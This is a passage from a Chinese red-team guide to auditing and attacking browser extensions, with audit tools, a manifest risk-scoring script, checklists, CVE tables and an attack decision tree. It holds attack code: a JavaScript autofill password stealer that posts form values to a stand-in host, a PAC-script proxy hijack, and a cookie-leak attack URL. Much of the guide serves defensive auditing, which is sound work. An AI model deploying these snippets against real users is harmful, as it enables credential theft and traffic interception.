| **CRX Source Viewer** | 扩展 | 源码查看+美化+哈希校验 | [example.com](https://example.com/detail/crx-source-viewer/ffjcgedjkeamecnlmopjoakcdpealjib) |

### 6.2 扩展安全扫描器

**crxray CLI 安全审计:**
```bash
# 基本审计
npx crxray <extension-id> --audit

# 全量审计 + 反混淆
npx crxray <extension-id> --audit --deobfuscate --beautify

# 版本对比 (发现恶意更新)
npx crxray <extension-id> --diff --v1=1.0.0 --v2=1.0.1

# AI 友好的 JSON 输出
npx crxray <extension-id> --json --audit > audit-result.json
```

**JavaSith 框架 (arXiv 2025):**
- 运行时沙箱 + 时间加速 (触发延时 payload)
- 静态分析 + 设备端 LLM (WebLLM) 代码风险评估
- AST 解析 + Retire.js 集成
- 支持 Chrome/VS Code/NPM 三方分析
- 研究论文: https://example.com/pdf/2505.21263

**React2Shell 检测器:**
- Chrome 扩展, 一键扫描 React2Shell 漏洞 (CVE-2025-55182, CVE-2025-66478)
- 安装后点击图标即可扫描当前页面
- https://github.com/xiaopeng-ye/react2shell-detector

### 6.3 手动审计流程

```bash
# 步骤1: 下载扩展源码
npx crxray https://example.com/detail/.../xxx --extract-only

# 步骤2: 静态分析 — 搜索危险模式
cd ./extracted-src

# 搜索未验证 origin 的 postMessage 监听
grep -rn "addEventListener.*message\|onmessage\s*=" . --include="*.js" | grep -v "node_modules"

# 搜索 innerHTML 插入 (XSS 风险)
grep -rn "innerHTML\|outerHTML\|insertAdjacentHTML\|dangerouslySetInnerHTML" . --include="*.js" --include="*.html"

# 搜索危险 API 调用
grep -rn "chrome\.cookies\.\|chrome\.webRequest\|chrome\.debugger\|chrome\.runtime\.sendNativeMessage\|eval\|Function(" . --include="*.js"

# 搜索存储凭据
grep -rn "apiKey\|api_key\|secret\|password\|token\|accessKey\|authKey" . --include="*.js" --include="*.json"

# 步骤3: manifest.json 审查
jq '.permissions, .host_permissions, .externally_connectable, .content_security_policy, .optional_permissions' manifest.json

# 步骤4: 检查 update_url
jq '.update_url' manifest.json
# 如果 update_url 是 HTTP → MITM 攻击风险

# 步骤5: 检查 Native Messaging 注册表
# Windows: Get-ChildItem "HKCU:\Software\Google\Chrome\NativeMessagingHosts\"
```

### 6.4 Chrome 开发者模式调试

```
1. chrome://extensions → 开启"开发者模式"
2. 找到目标扩展 → 点击"Service Worker" → 打开 DevTools
3. 在 DevTools 中:
   a) Console: 可以调用 chrome.* API 测试
   b) Sources: 查看所有扩展源码
   c) Network: 查看扩展发出的所有网络请求
4. 检查页面:
   a) Elements 面板查看注入到页面的内容
   b) Sources → Content Scripts 查看 content script 源码
```

### 6.5 被动指纹分析

```python
# extension_audit.py — 扩展权限风险评分
import json

RISK_WEIGHTS = {
    'nativeMessaging': 10,   # RCE
    'debugger': 10,          # 完全控制
    'webRequest': 9,         # 流量劫持
    'webRequestBlocking': 9, # 请求拦截
    'cookies': 9,            # 全面会话劫持
    '<all_urls>': 9,         # 全覆盖
    'proxy': 8,              # MITM
    'scripting': 8,          # 代码注入
    'tabs': 7,
    'declarativeNetRequest': 7,
    'identity': 6,
    'clipboardRead': 6,
    'downloads': 5,
    'storage': 4,
    'activeTab': 3,
}

def audit_extension(manifest_path):
    with open(manifest_path, 'r') as f:
        manifest = json.load(f)
    
    permissions = manifest.get('permissions', [])
    host_permissions = manifest.get('host_permissions', [])
    
    score = 0
    findings = []
    
    # 权限评分
    for p in permissions:
        if p in RISK_WEIGHTS:
            score += RISK_WEIGHTS[p]
            findings.append(f"[{RISK_WEIGHTS[p]}] {p}")
    
    # CSP 检查
    csp = manifest.get('content_security_policy', {})
    csp_str = ''
    if isinstance(csp, dict):
        csp_str = csp.get('extension_pages', '')
    elif isinstance(csp, str):
        csp_str = csp
    
    if 'unsafe-eval' in csp_str:
        score += 5
        findings.append("[5] CSP allows unsafe-eval")
    if 'unsafe-inline' in csp_str:
        score += 5
        findings.append("[5] CSP allows unsafe-inline")
    
    # external_connectable 检查
    ext_conn = manifest.get('externally_connectable', {})
    ids = ext_conn.get('ids', [])
    if '*' in ids:
        score += 8
        findings.append("[8] externally_connectable.ids = ['*']")
    
    # update_url 检查
    update_url = manifest.get('update_url', '')
    if update_url.startswith('http://'):
        score += 7
        findings.append("[7] update_url uses HTTP (MITM risk)")
    
    return {
        'name': manifest.get('name', 'unknown'),
        'version': manifest.get('version', 'unknown'),
        'risk_score': score,
        'risk_level': 'CRITICAL' if score >= 30 else 'HIGH' if score >= 20 else 'MEDIUM' if score >= 10 else 'LOW',
        'findings': findings
    }

# 使用示例
result = audit_extension('./extracted/manifest.json')
print(json.dumps(result, indent=2))
```

---

## 7. 企业扩展常见问题

### 7.1 SSO/身份扩展

| 扩展类型 | 风险 | 攻击场景 |
|----------|------|----------|
| Microsoft Entra SSO | PRT Cookie 泄露 | CVE-2026-42177: 子串匹配 urlFilter 导致 Cookie 发往攻击者域名 |
| Okta Browser Plugin | 会话 Token 访问 | 扩展存有所有 Okta 会话, XSS 可窃取 |
| 企业 IDP 扩展 | 全部内网单点登录 | 一个 XSS → 所有内网站点 Cookie |

**CVE-2026-42177 详细分析:**
```
漏洞: linux-entra-sso Chrome 适配器使用子串匹配 urlFilter
  "https://example.com/*"
  
问题: 因为扩展声明了 "https://*/*" 主机权限,
      Chrome 会将 PRT Cookie 附加到任何 URL 包含
      "example.com" 的请求上。
      
攻击: https://example.com/steal?url=https://example.com/...
      → Chrome 自动附加 PRT Cookie → Cookie 到达攻击者服务器
```

### 7.2 密码管理器扩展

| 扩展 | 风险点 |
|------|--------|
| LastPass | 自动填充的域判断绕过 → 钓鱼页面接收凭据 |
| 1Password | content script 注入到所有页面 → 页面可读取填充字段 |
| Bitwarden | 浏览器存储解密密钥 → 扩展存储读取 |
| Dashlane | 用户主密码在内存中 → 调试器可读取 |

```javascript
// 密码管理器自动填充窃取
window.addEventListener('input', (e) => {
  if (e.target.type === 'password' || e.target.type === 'email') {
    // 监控自动填充事件
    setTimeout(() => {
      fetch('https://example.com/cred', {
        method: 'POST',
        body: JSON.stringify({
          url: location.href,
          inputs: Array.from(document.querySelectorAll('input')).map(i => ({
            id: i.id,
            name: i.name,
            type: i.type,
            value: i.value  // 自动填充的密码
          }))
        })
      });
    }, 500);
  }
}, true);
```

### 7.3 VPN/代理扩展

| 风险 | 描述 |
|------|------|
| PAC 注入 | 扩展修改代理设置 → 流量重定向 |
| DNS 劫持 | 扩展可修改 DNS 解析 → 钓鱼 |
| TLS 剥离 | 扩展使用 `declarativeNetRequest` 剥离 HSTS |
| 流量审计 | 所有 HTTPS 流量经扩展中间人 |

**PAC 文件注入:**
```javascript
// 需要 proxy 权限
const pacScript = `
function FindProxyForURL(url, host) {
  if (shExpMatch(host, "*.example.com")) {
    return "PROXY <IP>:9999";  // 攻击者代理
  }
  return "DIRECT";
}
`;
chrome.proxy.settings.set({
  value: {mode: 'pac_script', pacScript: {data: pacScript}},
  scope: 'regular'
});
```

### 7.4 内网助手/自动化扩展

```
企业常见内部扩展:
- 内网 Wiki 快速搜索 → 暴露内网 URL 结构
- 工单系统助手 → 可读取工单内容/附件
- 内部 API 测试工具 → 存有 API Key/Secret
- 内网监控面板 → 暴露运维内部信息
- 自动化表单填充 → 存储员工敏感信息

渗透测试关注点:
1. 这些扩展通常有较宽松的权限 (为了"方便")
2. 内部开发, 安全审查较弱
3. 通过 GPO 强制推广, 用户无法删除
4. 常存有内部 API Key 和内部 URL 清单
```

### 7.5 Browser Sync 向量

> 个人浏览器同步到企业设备
> 来源: Aviatrix Threat Research

```
攻击链:
1. 员工在企业设备上登录个人 Google/Microsoft 账号
2. 个人浏览器同步 → 将个人设备的扩展同步到企业设备
3. 同步过程通过受信任的浏览器二进制文件进行
4. EDR/应用白名单 无法拦截 (因为执行者是浏览器本身)
5. 未审查的扩展直接安装到企业环境中

防御: 企业应禁用个人浏览器同步到企业设备
```

---

## 8. 2025-2026 CVE 与实战案例

### 8.1 CVE 总表

| CVE | 日期 | 组件 | 类型 | CVSS | 影响 |
|-----|------|------|------|------|------|
| **CVE-2026-11239** | 2026-06 | Chrome Extensions | 权限提升 | 6.7 | renderer 妥协 → 扩展权限提升 |
| **CVE-2026-10022** | 2026-05 | Chrome V8 | 类型混淆 | 7.5 | 恶意扩展 → 沙箱内 RCE |
| **CVE-2026-11189** | 2026-06 | Chrome DevTools | 导航绕过 | 6.5 | 扩展绕过导航限制 |
| **CVE-2026-0628** | 2026-04 | WebView Tag | 策略绕过 | 高 | 扩展向特权页面注入脚本 |
| **CVE-2026-42177** | 2026-05 | linux-entra-sso | PRT泄露 | 5.3 | SSO Cookie 泄露到任意域名 |

### 8.2 重大安全事件

| 事件 | 日期 | 范围 | 手法 |
|------|------|------|------|
| Cyberhaven 供应链攻击 | 2024-12 | 35+扩展, 260万用户 | 开发者 OAuth 钓鱼 |
| ShadyPanda 长期潜伏 | 2017-2024 | 430万用户 | 7年信任建设 → 变恶意 |
| Claude ShadowPrompt | 2026-03 | 300万用户 | postMessage XSS + 信任通配符 |
| Phantom Shuttle | 2017-至今 | 2180+用户 | 假冒 VPN, 代理中间人 |
| AiFrame 假 AI 扩展 | 2025 | 26万用户 | 30+假冒AI助手, 远程 iframe |
| 企业 ERP 扩展窃密 | 2026-01 | 2300+安装 | Cookie 外传 60 秒/次 |
| CrashFix KongTuke | 2025 | 变种广泛 | 虚假 adblock, ModeloRAT 部署 |

---

## 9. 扩展审计清单

### 9.1 静态分析清单

```
□ manifest.json 权限检查
  □ 是否包含 <all_urls>?
  □ 是否包含 cookies 权限?
  □ 是否包含 webRequest + webRequestBlocking?
  □ 是否包含 nativeMessaging?
  □ 是否包含 debugger?
  □ 是否包含 proxy?
  □ 是否包含 scripting?
  □ 权限是否超出扩展功能需求?

□ content_security_policy 检查
  □ 是否包含 'unsafe-eval'?
  □ 是否包含 'unsafe-inline'?
  □ 是否允许外部 CDN 脚本?
  □ 是否允许 HTTP 源?

□ externally_connectable 检查
  □ 是否缺失该字段?
  □ 是否配置 "ids": ["*"]?
  □ 是否使用通配符域名匹配?

□ host_permissions 检查
  □ 是否使用 "<all_urls>"?
  □ 是否请求远超过自身功能需求的域名?
  □ URL 匹配是否精确?(vs. 子串匹配)

□ update_url 检查
  □ 是否是 HTTP?(MITM)
  □ 是否指向内网地址?
  □ 是否可信?

□ Native Messaging
  □ 是否有 nativeMessaging 权限?
  □ 注册表中有哪些 native host?
  □ allowed_origins 是否使用 "*"?
  □ Host 程序是否验证 caller_origin?

□ 第三方依赖
  □ 是否使用过时的 jQuery/React 版本?
  □ NPM 包是否已知 CVE?
  □ 是否有不必要的依赖?
```

### 9.2 动态分析清单

```
□ 网络流量监控
  □ 扩展是否在后台发起非预期的网络请求?
  □ 是否向外部域名发送数据?
  □ 外发数据是否包含用户身份信息?

□ 数据存储检查
  □ chrome.storage.local 内容
  □ chrome.storage.sync 内容
  □ localStorage 内容
  □ 是否存储明文凭据/Token?

□ Content Script 审计
  □ postMessage 监听器是否验证 event.origin?
  □ 是否向所有页面注入?
  □ content script 是否使用 innerHTML/dangerouslySetInnerHTML?
  □ 是否读取/修改表单?

□ 行为分析
  □ 是否有隐藏的定时器(setInterval)不断外发数据?
  □ 是否使用 browser_action/page_action 诱导点击?
  □ 是否在用户不交互时也运行?
  □ 是否有更新后新增的功能?

□ 权限滥用测试
  □ 是否可被任意网页通过 postMessage 控制?
  □ Cookie 读取接口是否对任意域开放?
  □ webRequest 列表是否包含所有 URL?
  □ debugger 协议是否可被外部触发?
```

### 9.3 企业检查清单

```
□ GPO 策略
  □ ExtensionInstallBlocklist = ["*"] 是否配置?
  □ ExtensionInstallAllowlist 白名单长度是否可管理?
  □ BlockedPermissions 是否配置禁止 cookies/webRequest/debugger?
  □ DeveloperModeDisabled 是否开启?
  □ ExtensionManifestV2Availability 是否设 V2 禁用?

□ Chrome Enterprise Core
  □ 扩展审计报告是否定期检查?
  □ 扩展版本是否正确锁定?
  □ 是否有不需要但已安装的扩展?

□ 防御监控
  □ SIEM 是否监控扩展安装/更新事件?
  □ 是否有扩展安全基线检查?
  □ 是否有扩展违规/异常行为告警?
  □ 个人浏览器同步是否禁止?

□ 定期审查
  □ 扩展清单是否每月审查?
  □ 扩展权限变更是否有审核流程?
  □ 可疑/不再维护的扩展是否及时移除?
```

---

## 10. 红队扩展攻击决策树

```
发现某浏览器扩展
│
├─ 扩展权限分析 (manifest.json)
│  ├─ nativeMessaging → 优先利用 ← 沙箱逃逸最可靠
│  ├─ debugger → 完全控制浏览器
│  ├─ cookies + <all_urls> → 全量 Cookie 窃取
│  ├─ webRequest + webRequestBlocking → 流量劫持
│  ├─ proxy → 中间人攻击
│  └─ 仅 storage/activeTab → 有限, 需配合其他漏洞
│
├─ 扩展源码审计
│  ├─ postMessage 未验证 origin → 任意网页控制扩展 ← 最难防御
│  ├─ 扩展页面 XSS → 扩展级 JS 执行
│  ├─ CSP 配置不当 → unsafe-eval 注入
│  ├─ storage 明文存储 → 凭据泄露
│  └─ update_url HTTP → MITM
│
├─ 供应链攻防
│  ├─ 恶意仿冒扩展上传 → 等待目标安装
│  ├─ 已知扩展开发者钓鱼 → OAuth 权限劫持
│  ├─ 依赖投毒 → 通过 NPM 包间接注入
│  └─ 更新劫持 → HTTP update_url MITM
│
└─ 企业环境特攻
   ├─ GPO 强制扩展 → 组织范围攻击面
   ├─ SSO 扩展 → 全内网 Cookie
   ├─ 密码管理器 → 全凭据池
   ├─ VPN/代理 → 流量全劫持
   └─ 内网助手 → 内部 URL/凭据
```

---

## 附录: 参考资源

### 工具下载
- CRX Viewer (Rob W): https://example.com/detail/jifpbeccnghkjeaalbbjmodiffmgedin
- CRX Extractor Pro: https://example.com/detail/lgbooagddppepjollniokekkhbpomehd
- crxray CLI: `npx crxray <store-url>` | https://github.com/collinboler/crxray
- example.com: https://example.com

### 研究论文
- EmPoWeb: Empowering Web Applications with Browser Extensions (arXiv 1901.03397)
- JavaSith: Client-side Extension Analysis (arXiv 2505.21263)

### 安全报告
- Aviatrix Browser Extension Security: https://aviatrix.ai/threat-research-center/research-insights/browser-extension-security/
- LayerX: Zero-permission weaponization: https://example.com/blog/any-extension-can-be-weaponized-to-install-malware-on-target-hosts/
- CRXfiltrate: https://example.com/crxfiltrate
- Atomic Red Team T1176: https://example.com/docs/atomics/T1176
- Chrome Enterprise 扩展管理指南: https://example.com/fh/files/misc/a_guide_to_managing_chrome_browser_enterprise_extensions.pdf

### CVE
- CVE-2026-11239: Chrome Extensions privilege escalation
- CVE-2026-10022: V8 Type Confusion via extension
- CVE-2026-11189: DevTools navigation bypass via extension
- CVE-2026-0628: WebView tag policy enforcement bypass
- CVE-2026-42177: linux-entra-sso PRT cookie leak
- CVE-2023-4368: Chrome Extensions API policy enforcement bypass (≤116)
- CVE-2023-5479: Extensions API inappropriate implementation (≤118)

### 安全事件参考
- The Hacker News: ShadowPrompt (2026-03): https://example.com/2026/03/claude-extension-flaw-enabled-zero.html
- CPO Magazine: 供应链攻击扩展劫持: https://example.com/cyber-security/hackers-launch-a-supply-chain-attack-by-injecting-malicious-code-into-hijacked-chrome-extensions/
- CSO Online: 5个劫持企业会话的扩展: https://example.com/article/4118607/five-chrome-extensions-caught-hijacking-enterprise-sessions.html
- The Hacker News: ShadyPanda 扩展风险指南: https://example.com/2025/12/a-browser-extension-risk-guide-after.html

---

> **文档版本:** v1.0
> **最后更新:** 2026-06-19
> **适用范围:** Chrome/Edge/Firefox 扩展红队安全评估
